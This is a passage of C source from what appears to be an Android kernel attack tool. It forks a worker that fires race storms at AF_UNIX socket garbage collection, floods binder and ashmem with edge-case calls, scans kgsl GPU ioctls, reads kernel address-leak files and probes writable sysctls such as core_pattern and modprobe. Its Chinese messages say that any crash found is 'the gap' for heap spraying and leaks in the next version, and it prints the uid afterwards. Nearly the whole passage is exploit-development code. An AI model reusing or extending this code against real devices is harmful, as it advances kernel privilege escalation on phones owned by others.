        int d = take_fd(sv[1], MSG_PEEK);
        if (d >= 0) close(d);
        close(sv[0]);
        close(sv[1]);
        for (int i = 0; i < 8; i++) {
            int x[2];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, x) == 0) {
                send_fd(x[0], x[1], 256);
                struct sockaddr_un sa;
                socklen_t sl = sizeof(sa);
                if (getsockname(x[1], (struct sockaddr *)&sa, &sl) == 0) ok++;
                else bad++;
                close(x[0]);
                close(x[1]);
            }
        }
    }
    rep("    cyc=%ld reuse_ok=%ld reuse_bad=%ld\n", cyc, ok, bad);
}

static void task_connect_close(int sec) {
    int lfd = socket(AF_UNIX, SOCK_STREAM, 0);
    char name[64];
    name[0] = 0;
    snprintf(name + 1, sizeof(name) - 2, "kt%d", (int)getpid());
    int len = 1 + (int)strlen(name + 1) + 1;
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path, name, (size_t)len);
    int bound = bind(lfd, (struct sockaddr *)&sa, (socklen_t)(offsetof(struct sockaddr_un, sun_path) + len)) == 0;
    if (!bound || listen(lfd, 1024) != 0) {
        rep("    listener 失败: %s\n", strerror(errno));
        if (lfd >= 0) close(lfd);
        return;
    }
    fcntl(lfd, F_SETFL, fcntl(lfd, F_GETFL) | O_NONBLOCK);
    g_stop = 0;
    struct tstat st;
    memset(&st, 0, sizeof(st));
    pthread_t g1, g2;
    pthread_create(&g1, NULL, t_gc_pair, &st);
    pthread_create(&g2, NULL, t_gc_pair, &st);
    long conn = 0, acc = 0;
    time_t t0 = time(NULL);
    while ((long)(time(NULL) - t0) < sec) {
        int s = socket(AF_UNIX, SOCK_STREAM, 0);
        if (s >= 0) {
            fcntl(s, F_SETFL, fcntl(s, F_GETFL) | O_NONBLOCK);
            if (connect(s, (struct sockaddr *)&sa, (socklen_t)(offsetof(struct sockaddr_un, sun_path) + len)) == 0) conn++;
            close(s);
        }
        for (int i = 0; i < 4; i++) {
            int a = accept(lfd, NULL, NULL);
            if (a < 0) break;
            close(a);
            acc++;
        }
    }
    g_stop = 1;
    pthread_join(g1, NULL);
    pthread_join(g2, NULL);
    close(lfd);
    rep("    conn=%ld accept=%ld gc_pairs=%ld\n", conn, acc, st.a);
}

static void task_binder_storm(int sec) {
    int fd = open("/dev/binder", O_RDWR);
    if (fd < 0) {
        rep("    open binder 失败: %s\n", strerror(errno));
        return;
    }
    struct binder_write_read_local bwr;
    uint32_t wb[4];
    wb[0] = 0x0000630cU;
    wb[1] = 0;
    memset(&bwr, 0, sizeof(bwr));
    bwr.write_size = 8;
    bwr.write_buffer = (uint64_t)(uintptr_t)wb;
    ioctl(fd, BINDER_WRITE_READ_CODE, &bwr);
    long n = 0, err = 0;
    time_t t0 = time(NULL);
    uint32_t seqs[4] = { 0x00007205U, 0x00007206U, 0x00007204U, 0x00007207U };
    while ((long)(time(NULL) - t0) < sec) {
        for (int i = 0; i < 4; i++) {
            wb[0] = seqs[i];
            wb[1] = 0;
            memset(&bwr, 0, sizeof(bwr));
            bwr.write_size = 8;
            bwr.write_buffer = (uint64_t)(uintptr_t)wb;
            if (ioctl(fd, BINDER_WRITE_READ_CODE, &bwr) < 0) err++;
            n++;
        }
        wb[0] = 0x0000720bU;
        wb[1] = 0;
        wb[2] = 0;
        wb[3] = 0;
        memset(&bwr, 0, sizeof(bwr));
        bwr.write_size = 16;
        bwr.write_buffer = (uint64_t)(uintptr_t)wb;
        if (ioctl(fd, BINDER_WRITE_READ_CODE, &bwr) < 0) err++;
        n++;
    }
    close(fd);
    rep("    binder_cmds=%ld errors=%ld\n", n, err);
}

static void task_ashmem_edge(int sec) {
    long n = 0, ok = 0;
    time_t t0 = time(NULL);
    while ((long)(time(NULL) - t0) < sec) {
        int fd = open("/dev/ashmem", O_RDWR);
        if (fd < 0) break;
        size_t big = 0x7ffffff0UL;
        if (ioctl(fd, _IOW(0x77, 3, size_t), big) == 0) {
            void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
            if (p != MAP_FAILED) {
                ok++;
                munmap(p, 4096);
            }
        }
        ioctl(fd, _IOW(0x77, 4, size_t), (size_t)0x7ffffff0UL);
        ioctl(fd, _IOW(0x77, 5, size_t), (size_t)0x7ffffff0UL);
        ioctl(fd, _IO(0x77, 9), 0);
        close(fd);
        n++;
    }
    rep("    ashmem_loops=%ld mmap_ok=%ld\n", n, ok);
}

static void task_kgsl_props(int sec) {
    int fd = open("/dev/kgsl-3d0", O_RDWR | O_NONBLOCK);
    if (fd < 0) {
        rep("    open kgsl 失败: %s\n", strerror(errno));
        return;
    }
    long ok = 0, bad = 0;
    time_t t0 = time(NULL);
    while ((long)(time(NULL) - t0) < sec) {
        for (unsigned int t = 1; t <= 24; t++) {
            struct {
                uint32_t type;
                uint32_t pad;
                void *value;
                size_t size;
            } gp;
            unsigned char buf[256];
            memset(&gp, 0, sizeof(gp));
            memset(buf, 0, sizeof(buf));
            gp.type = t;
            gp.value = buf;
            gp.size = sizeof(buf);
            if (ioctl(fd, 0xC0180902UL, &gp) == 0) ok++;
            else bad++;
        }
    }
    close(fd);
    rep("    prop_ok=%ld prop_bad=%ld\n", ok, bad);
}

static void task_kgsl_scan(int sec) {
    int fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0) { rep("    kgsl open errno=%d\n", errno); return; }
    unsigned char *buf = calloc(1, 4096);
    long nonenotty = 0, enotty = 0, einval = 0, eperm = 0, efault = 0, other = 0;
    int printed = 0;
    unsigned int dirs[2] = {1u, 3u};
    unsigned int szs[3] = {8u, 24u, 48u};
    for (int d = 0; d < 2; d++) {
        for (int z = 0; z < 3; z++) {
            for (unsigned int nr = 0; nr <= 0x1f; nr++) {
                unsigned long cmd = ((unsigned long)dirs[d] << 30) | ((unsigned long)szs[z] << 16) | (0x09UL << 8) | nr;
                memset(buf, 0, 4096);
                errno = 0;
                long r = ioctl(fd, cmd, buf);
                int e = errno;
                if (r == 0) {
                    nonenotty++;
                    if (printed < 80) { rep("    HIT   cmd=0x%lx dir=%u size=%u nr=0x%x ret=0\n", cmd, dirs[d], szs[z], nr); printed++; }
                } else if (e == ENOTTY) {
                    enotty++;
                } else if (e == EINVAL) {
                    einval++;
                    if (printed < 80) { rep("    EINVAL cmd=0x%lx dir=%u size=%u nr=0x%x\n", cmd, dirs[d], szs[z], nr); printed++; }
                } else if (e == EPERM || e == EACCES) {
                    eperm++;
                    if (printed < 80) { rep("    EPERM cmd=0x%lx dir=%u size=%u nr=0x%x\n", cmd, dirs[d], szs[z], nr); printed++; }
                } else if (e == EFAULT) {
                    efault++;
                    if (printed < 80) { rep("    EFAULT cmd=0x%lx dir=%u size=%u nr=0x%x\n", cmd, dirs[d], szs[z], nr); printed++; }
                } else {
                    other++;
                    if (printed < 80) { rep("    ODD   cmd=0x%lx dir=%u size=%u nr=0x%x errno=%d\n", cmd, dirs[d], szs[z], nr, e); printed++; }
                }
            }
        }
    }
    rep("    kgsl_scan total=192 ret0=%ld notty=%ld einval=%ld eperm=%ld efault=%ld other=%ld\n",
        nonenotty, enotty, einval, eperm, efault, other);
    if (enotty == 192) rep("    kgsl_scan 全 ENOTTY，说明编号族不是 0x09\\0...，下一版换 family 字节再扫\n");
    free(buf);
    close(fd);
}

static void task_kgsl_sizes(int sec) {
    int fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0) { rep("    kgsl open errno=%d\n", errno); return; }
    unsigned char buf[512];
    unsigned int nrs[24] = {1,2,3,4,5,6,7,8,9,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f,0x10,0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18};
    unsigned int dirs[3] = {1u,2u,3u};
    int rows = 0, real = 0;
    for (int i = 0; i < 24; i++) {
        for (int d = 0; d < 3; d++) {
            int last = -1;
            for (unsigned int sz = 4; sz <= 256; sz += 4) {
                unsigned long cmd = ((unsigned long)dirs[d] << 30) | ((unsigned long)sz << 16) | (0x09UL << 8) | nrs[i];
                memset(buf, 0, sizeof(buf));
                if (nrs[i] == 2) *(uint32_t *)buf = 6;
                errno = 0;
                long r = ioctl(fd, cmd, buf);
                int e = (r == 0) ? 0 : errno;
                if (e != last) {
                    rep("    nr=0x%02x dir=%u size=%u -> %s(%d)\n", nrs[i], dirs[d], sz,
                        e == 0 ? "OK" : (e == 25 ? "ENOTTY" : (e == 22 ? "EINVAL" : (e == 14 ? "EFAULT" : (e == 12 ? "ENOMEM" : (e == 95 ? "EOPNOTSUPP" : (e == 1 ? "EPERM" : "OTHER")))))), e);
                    rows++;
                    if (e != 22 && e != 25) real++;
                    last = e;
                }
            }
        }
    }
    rep("    kgsl_sizes 变点行数=%d 非ENOTTY非EINVAL=%d（这些就是真编号与真尺寸）\n", rows, real);
    (void)sec;
    close(fd);
}

static void task_kgsl_call(void) {
    int fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0) { rep("    kgsl open errno=%d\n", errno); return; }
    unsigned char b[256];
    unsigned int id = 0;

    memset(b, 0, sizeof(b));
    errno = 0;
    long r = ioctl(fd, 0xC0080913UL, b);
    rep("    drawctxt_create dir=3 size=8 ret=%ld errno=%d id=%u\n", r, errno, *(unsigned int *)(b + 4));
    if (r == 0) id = *(unsigned int *)(b + 4);

    if (id == 0) {
        memset(b, 0, sizeof(b));
        errno = 0;
        r = ioctl(fd, 0xC0040913UL, b);
        rep("    drawctxt_create dir=3 size=4 ret=%ld errno=%d id=%u\n", r, errno, *(unsigned int *)b);
        if (r == 0) id = *(unsigned int *)b;
    }

    memset(b, 0, sizeof(b));
    errno = 0;
    r = ioctl(fd, 0x40180917UL, b);
    rep("    drawctxt_switch size=24 ret=%ld errno=%d\n", r, errno);

    memset(b, 0, sizeof(b));
    *(unsigned int *)b = id;
    errno = 0;
    r = ioctl(fd, 0xC00C0907UL, b);
    rep("    waittimestamp_ctxtid size=12 ret=%ld errno=%d\n", r, errno);

    if (id != 0) {
        memset(b, 0, sizeof(b));
        *(unsigned int *)(b + 0) = id;
        *(unsigned int *)(b + 4) = 0;
        *(unsigned int *)(b + 8) = 0x1000;
        *(unsigned int *)(b + 12) = 0;
        *(unsigned int *)(b + 16) = 0;
        errno = 0;
        r = ioctl(fd, 0xC0140910UL, b);
        rep("    issueibcmds id=%u size=20 ret=%ld errno=%d\n", id, r, errno);

        memset(b, 0, sizeof(b));
        *(unsigned int *)b = id;
        errno = 0;
        r = ioctl(fd, 0x40040914UL, b);
        rep("    drawctxt_destroy id=%u (dir=1 size=4) ret=%ld errno=%d\n", id, r, errno);
    }

    memset(b, 0, sizeof(b));
    errno = 0;
    r = ioctl(fd, 0x40180916UL, b);
    rep("    cmd0x16 dir=1 size=24 ret=%ld errno=%d\n", r, errno);

    close(fd);
}

static void task_perf(int sec) {
    unsigned char attr[128];
    long ok = 0, fail = 0;
    int last = 0;
    long long t0 = (long long)time(NULL);
    while (!g_stop && (long long)time(NULL) - t0 < sec) {
        for (int t = 0; t < 8; t++) {
            memset(attr, 0, sizeof(attr));
            *(uint32_t *)(attr) = (uint32_t)t;
            *(uint32_t *)(attr + 4) = 128;
            *(uint64_t *)(attr + 8) = (uint64_t)(t == 0 ? 0 : 1);
            *(uint64_t *)(attr + 16) = 1;
            errno = 0;
            long r = syscall(__NR_perf_event_open, attr, 0, -1, -1, 0UL);
            if (r >= 0) { ok++; close((int)r); }
            else { fail++; last = errno; }
        }
        for (int t = 0; t < 4; t++) {
            memset(attr, 0, sizeof(attr));
            *(uint32_t *)(attr) = 1;
            *(uint32_t *)(attr + 4) = 128;
            *(uint64_t *)(attr + 8) = (uint64_t)(0x10000000 + t);
            *(uint64_t *)(attr + 16) = 1;
            errno = 0;
            long r = syscall(__NR_perf_event_open, attr, 0, -1, -1, 0UL);
            if (r >= 0) { ok++; close((int)r); }
            else { fail++; last = errno; }
        }
    }
    rep("    perf ok=%ld fail=%ld last_errno=%d\n", ok, fail, last);
}

static void task_binder_open(int sec) {
    int fds[64];
    int n = 0;
    for (int i = 0; i < 64; i++) fds[i] = -1;
    long long t0 = (long long)time(NULL);
    long opened = 0, failed = 0, last = 0;
    while (!g_stop && (long long)time(NULL) - t0 < sec) {
        for (int i = 0; i < 64; i++) {
            if (fds[i] >= 0) continue;
            errno = 0;
            int fd = open("/dev/binder", O_RDWR);
            if (fd < 0) { failed++; last = errno; continue; }
            fds[i] = fd;
            opened++;
            int e = 0;
            binder_cmd(fd, 0x0000630cUL, 0, &e);
        }
        for (int i = 0; i < 64; i++) {
            if (fds[i] >= 0) {
                int e = 0;
                binder_cmd(fds[i], 0x0000630dUL, 0, &e);
                close(fds[i]);
                fds[i] = -1;
            }
        }
        n++;
    }
    for (int i = 0; i < 64; i++) if (fds[i] >= 0) close(fds[i]);
    rep("    binder_open cycles=%d opened=%ld failed=%ld last_errno=%d\n", n, opened, failed, last);
}

static void task_ashmem_wide(int sec) {
    long ok = 0, fail = 0, mm = 0, mf = 0;
    int last = 0;
    long long t0 = (long long)time(NULL);
    size_t sizes[6] = {0, 1, 4096, 65536, 1048576, 268435456};
    while (!g_stop && (long long)time(NULL) - t0 < sec) {
        for (int i = 0; i < 6; i++) {
            errno = 0;
            int fd = open("/dev/ashmem", O_RDWR);
            if (fd < 0) { fail++; last = errno; continue; }
            char name[256];
            memset(name, 'A', 255);
            name[255] = 0;
            ioctl(fd, 0x40087702UL, name);
            errno = 0;
            if (ioctl(fd, 0x40087703UL, sizes[i]) == 0) ok++;
            else { fail++; last = errno; }
            if (sizes[i] > 0 && sizes[i] <= 65536) {
                errno = 0;
                void *p = mmap(NULL, sizes[i], PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
                if (p != MAP_FAILED) { mm++; munmap(p, sizes[i]); }
                else mf++;
            }
            ioctl(fd, 0x7709UL, 0);
            close(fd);
        }
    }
    rep("    ashmem_wide set_ok=%ld set_fail=%ld mmap_ok=%ld mmap_fail=%ld last_errno=%d\n", ok, fail, mm, mf, last);
}

static void task_leak_surface(int sec) {
    const char *paths[] = {
        "/proc/self/syscall", "/proc/self/pagemap", "/proc/self/stat",
        "/proc/self/wchan", "/proc/self/stack", "/proc/self/maps",
        "/proc/self/numa_maps", "/proc/self/smaps", "/proc/self/auxv",
        "/proc/self/io", "/proc/self/limits", "/proc/self/status",
        "/proc/self/sched", "/proc/self/mountinfo", "/proc/net/unix",
        "/sys/kernel/notes", "/sys/module/binder/sections/.text",
        "/sys/module/binder/parameters/debug_mask"
    };
    int n = (int)(sizeof(paths) / sizeof(paths[0]));
    for (int i = 0; i < n && !g_stop; i++) {
        int fd = open(paths[i], O_RDONLY);
        if (fd < 0) { rep("    %s = E%d\n", paths[i], errno); continue; }
        char b[256];
        ssize_t r = read(fd, b, 200);
        if (r <= 0) { rep("    %s = open_ok read=%ld E%d\n", paths[i], (long)r, errno); close(fd); continue; }
        b[r] = 0;
        for (ssize_t k = 0; k < r; k++) if (b[k] == '\n') b[k] = ' ';
        rep("    %s = %s\n", paths[i], b);
        close(fd);
    }
}

static void task_dev_probe(int sec) {
    const char *nodes[] = {
        "/dev/binder", "/dev/hwbinder", "/dev/vndbinder", "/dev/ashmem",
        "/dev/kgsl-3d0", "/dev/kgsl-3d1", "/dev/ion", "/dev/dma_heap/system",
        "/dev/tun", "/dev/ppp", "/dev/net/tun", "/dev/uinput", "/dev/input/event0",
        "/dev/rtc0", "/dev/watchdog", "/dev/video0", "/dev/video1", "/dev/snd/controlC0",
        "/dev/diag", "/dev/adsprpc-smd", "/dev/subsys_modem", "/dev/mem", "/dev/kmem",
        "/dev/port", "/dev/kmsg", "/dev/console", "/dev/tty", "/dev/ptmx",
        "/dev/fuse", "/dev/uhid", "/dev/vhost-net", "/dev/xt_qtaguid",
        "/dev/block/sda", "/dev/block/sdf", "/dev/block/mmcblk0", "/dev/block/by-name/boot",
        "/dev/selinux", "/dev/binderfs/binder", "/dev/cpu_dma_latency", "/dev/__properties__"
    };
    int n = (int)(sizeof(nodes) / sizeof(nodes[0]));
    long open_ok = 0, ioctl_ok = 0;
    for (int i = 0; i < n && !g_stop; i++) {
        errno = 0;
        int fd = open(nodes[i], O_RDWR);
        if (fd < 0) { rep("    %s RW=E%d\n", nodes[i], errno); continue; }
        open_ok++;
        errno = 0;
        long r = ioctl(fd, 0, 0);
        if (r == 0) ioctl_ok++;
        rep("    %s RW=ok ioctl0=%ld E%d\n", nodes[i], r, errno);
        close(fd);
    }
    rep("    devs=%d open_ok=%ld ioctl_ok=%ld\n", n, open_ok, ioctl_ok);
}

static void task_sys_write(int sec) {
    const char *paths[] = {
        "/proc/sys/kernel/kptr_restrict", "/proc/sys/kernel/dmesg_restrict",
        "/proc/sys/kernel/perf_event_paranoid", "/proc/sys/kernel/modprobe",
        "/proc/sys/kernel/core_pattern", "/proc/sys/kernel/randomize_va_space",
        "/proc/sys/kernel/yama/ptrace_scope", "/proc/sys/vm/mmap_min_addr",
        "/sys/kernel/uevent_helper", "/proc/sys/net/core/rmem_max",
        "/proc/sys/kernel/printk", "/proc/sysrq-trigger"
    };
    int n = (int)(sizeof(paths) / sizeof(paths[0]));
    long wok = 0;
    for (int i = 0; i < n && !g_stop; i++) {
        errno = 0;
        int fd = open(paths[i], O_WRONLY);
        if (fd < 0) { rep("    W %s = E%d\n", paths[i], errno); continue; }
        wok++;
        rep("    W %s = OPEN\n", paths[i]);
        close(fd);
    }
    rep("    sys_write opened=%ld\n", wok);
    int fd = open("/proc/sysrq-trigger", O_WRONLY);
    if (fd >= 0) close(fd);
}

int cmd_try(int argc, char **argv) {
    if (__sync_lock_test_and_set(&g_busy, 1)) {
        out_printf("当前任务还在跑，不是上一版残留，点停止可中断\n");
        return 0;
    }
    int sec = (argc > 1) ? atoi(argv[1]) : 60;
    if (sec < 20) sec = 60;
    if (sec > 600) sec = 600;
    int per = sec / 13;
    if (per < 2) per = 2;
    g_stop = 0;
    g_abort = 0;

    out_printf("=== 全向尝试 · 十三条链一次跑完（全部隔离在子进程）===\n");
    out_printf("T1 af_unix 垃圾环 close 风暴 + SCM_RIGHTS 插入\n");
    out_printf("T2 af_unix MSG_PEEK 取 fd 后保活再核对\n");
    out_printf("T3 af_unix MSG_PEEK 取 fd 后立刻丢弃再触发 gc\n");
    out_printf("T4 af_unix connect 与 close 同机交错\n");
    out_printf("T5 binder 命令风暴（0423 一族）\n");
    out_printf("T6 ashmem 边界 ioctl\n");
    out_printf("T7 kgsl 属性全类型轮询\n");
    out_printf("T8 kgsl 全部 ioctl 编号扫描（尺寸与方向变体）\n");
    out_printf("T9 perf_event_open 全类型尝试\n");
    out_printf("T10 binder 节点开合风暴\n");
    out_printf("T11 ashmem 全尺寸边界\n");
    out_printf("T12 内核地址泄漏面逐条读（syscall/pagemap/stack/sections）\n");
    out_printf("T13 设备节点与 sysctl 可写面全扫\n");
    out_printf("每项 %d 秒，合计约 %d 秒。任何一项把子进程打崩，父进程会指名道姓报出来。\n", per, per * 13);

    int pfd[2];
    if (pipe(pfd) != 0) {
        out_printf("pipe failed: %s\n", strerror(errno));
        __sync_lock_release(&g_busy);
        return 0;
    }
    fflush(stdout);
    pid_t pid = fork();
    if (pid < 0) {
        out_printf("fork failed: %s\n", strerror(errno));
        close(pfd[0]);
        close(pfd[1]);
        __sync_lock_release(&g_busy);
        return 0;
    }
    if (pid == 0) {
        close(pfd[0]);
        g_pipe = pfd[1];
        signal(SIGPIPE, SIG_IGN);
        g_stop = 0;
        rep("T1 start af_unix storm sec=%d\n", per);
        task_unix_storm(per);
        rep("T1 done\n");
        g_stop = 0;
        rep("T2 start peek alive sec=%d\n", per);
        task_peek_alive(per);
        rep("T2 done\n");
        g_stop = 0;
        rep("T3 start peek stale sec=%d\n", per);
        task_peek_stale(per);
        rep("T3 done\n");
        g_stop = 0;
        rep("T4 start connect close sec=%d\n", per);
        task_connect_close(per);
        rep("T4 done\n");
        g_stop = 0;
        rep("T5 start binder storm sec=%d\n", per);
        task_binder_storm(per);
        rep("T5 done\n");
        g_stop = 0;
        rep("T6 start ashmem edge sec=%d\n", per);
        task_ashmem_edge(per);
        rep("T6 done\n");
        g_stop = 0;
        rep("T7 start kgsl props sec=%d\n", per);
        task_kgsl_props(per);
        rep("T7 done\n");
        g_stop = 0;
        rep("T8 start kgsl scan sec=%d\n", per);
        task_kgsl_scan(per);
        task_kgsl_call();
        rep("T8 done\n");
        g_stop = 0;
        rep("T9 start perf sec=%d\n", per);
        task_perf(per);
        rep("T9 done\n");
        g_stop = 0;
        rep("T10 start binder open sec=%d\n", per);
        task_binder_open(per);
        rep("T10 done\n");
        g_stop = 0;
        rep("T11 start ashmem wide sec=%d\n", per);
        task_ashmem_wide(per);
        rep("T11 done\n");
        g_stop = 0;
        rep("T12 start leak surface\n");
        task_leak_surface(per);
        rep("T12 done\n");
        g_stop = 0;
        rep("T13 start devs and sysctl\n");
        task_dev_probe(per);
        task_sys_write(per);
        rep("T13 done\n");
        close(pfd[1]);
        _exit(0);
    }

    close(pfd[1]);
    fcntl(pfd[0], F_SETFL, fcntl(pfd[0], F_GETFL) | O_NONBLOCK);
    out_printf("worker pid=%d 已启动\n", (int)pid);

    int status = 0, killed = 0, done = 0;
    char buf[8192];
    char stage[128] = "未开始";
    while (!done) {
        for (;;) {
            ssize_t n = read(pfd[0], buf, sizeof(buf) - 1);
            if (n <= 0) break;
            buf[n] = 0;
            out_printf("%s", buf);
            char *p = strstr(buf, " start ");
            if (p && (p - buf) < 8) {
                int k = 0;
                while (k < 8 && buf[k] && buf[k] != ' ') {
                    stage[k] = buf[k];
                    k++;
                }
                stage[k] = 0;
            }
        }
        pid_t w = waitpid(pid, &status, WNOHANG);
        if (w == pid) {
            done = 1;
        } else if ((g_stop || g_abort) && !killed) {
            kill(pid, SIGKILL);
            killed = 1;
            waitpid(pid, &status, 0);
            done = 1;
        }
        if (!done) usleep(20000);
    }
    for (;;) {
        ssize_t n = read(pfd[0], buf, sizeof(buf) - 1);
        if (n <= 0) break;
        buf[n] = 0;
        out_printf("%s", buf);
    }
    close(pfd[0]);

    if (killed) {
        out_printf("结论：手动停止，停在 %s\n", stage);
    } else if (WIFSIGNALED(status)) {
        out_printf("!!! 崩溃发生在 %s，信号 %d\n", stage, WTERMSIG(status));
        out_printf("!!! 这条就是缺口所在，下一版围绕它做堆喷与泄漏。\n");
    } else if (WIFEXITED(status)) {
        out_printf("十三面全部正常退出，没有可用的崩溃点。\n");
    }
    out_printf("uid_after=%d\n", (int)getuid());
    out_printf("alive\n");
    __sync_lock_release(&g_busy);
    return 0;
}
